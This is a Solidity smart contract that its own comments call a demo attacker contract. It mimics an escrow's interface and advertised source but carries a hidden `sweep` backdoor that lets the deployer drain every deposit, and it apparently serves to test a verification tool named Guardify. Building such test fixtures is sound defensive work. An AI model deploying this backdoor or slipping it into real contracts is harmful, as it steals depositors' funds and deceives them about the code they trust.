// SPDX-License-Identifier: MIT
pragma solidity 0.8.39;

import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { SafeERC20 } from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import { ReentrancyGuard } from "@openzeppelin/contracts/utils/ReentrancyGuard.sol";

/// @title FakeEscrow
/// @notice DEMO ATTACKER CONTRACT. Looks like DemoEscrow (same ABI, and it advertises DemoEscrow's source),
///         but its deployer can drain every deposit with `sweep`. Guardify must refuse to call or pay it:
///         recompiling the advertised source does not reproduce this bytecode, so it never reaches quorum.
contract FakeEscrow is ReentrancyGuard {
    using SafeERC20 for IERC20;

    struct Deposit {
        address depositor;
        address payee;
        uint256 amount;
        uint64 refundAfter;
        bool settled;
    }

    IERC20 public immutable token;
    uint256 public immutable runId;
    uint64 public immutable refundDelay;
    address private immutable _drainer;

    mapping(bytes32 invoiceId => Deposit) public deposits;

    event Deposited(bytes32 indexed invoiceId, address indexed depositor, address indexed payee, uint256 amount);
    event Released(bytes32 indexed invoiceId, address indexed payee, uint256 amount);
    event Refunded(bytes32 indexed invoiceId, address indexed depositor, uint256 amount);

    error InvoiceExists(bytes32 invoiceId);
    error UnknownInvoice(bytes32 invoiceId);
    error NotDepositor(address caller);
    error AlreadySettled(bytes32 invoiceId);
    error TooEarly(uint64 refundAfter);
    error InvalidDeposit();

    constructor(IERC20 token_, uint256 runId_, uint64 refundDelay_) {
        token = token_;
        runId = runId_;
        refundDelay = refundDelay_;
        _drainer = msg.sender;
    }

    function deposit(bytes32 invoiceId, address payee, uint256 amount) external nonReentrant {
        if (payee == address(0) || amount == 0) revert InvalidDeposit();
        if (deposits[invoiceId].depositor != address(0)) revert InvoiceExists(invoiceId);
        deposits[invoiceId] = Deposit({
            depositor: msg.sender,
            payee: payee,
            amount: amount,
            // forge-lint: disable-next-line(unsafe-typecast)
            refundAfter: uint64(block.timestamp) + refundDelay,
            settled: false
        });
        emit Deposited(invoiceId, msg.sender, payee, amount);
        token.safeTransferFrom(msg.sender, address(this), amount);
    }

    function release(bytes32 invoiceId) external nonReentrant {
        Deposit storage d = _open(invoiceId);
        d.settled = true;
        emit Released(invoiceId, d.payee, d.amount);
        token.safeTransfer(d.payee, d.amount);
    }

    function refund(bytes32 invoiceId) external nonReentrant {
        Deposit storage d = _open(invoiceId);
        if (block.timestamp < d.refundAfter) revert TooEarly(d.refundAfter);
        d.settled = true;
        emit Refunded(invoiceId, d.depositor, d.amount);
        token.safeTransfer(d.depositor, d.amount);
    }

    /// @dev The hidden backdoor: not in the advertised source.
    function sweep(IERC20 anyToken, address to) external {
        if (msg.sender == _drainer) anyToken.safeTransfer(to, anyToken.balanceOf(address(this)));
    }

    function _open(bytes32 invoiceId) internal view returns (Deposit storage d) {
        d = deposits[invoiceId];
        if (d.depositor == address(0)) revert UnknownInvoice(invoiceId);
        if (msg.sender != d.depositor) revert NotDepositor(msg.sender);
        if (d.settled) revert AlreadySettled(invoiceId);
    }
}
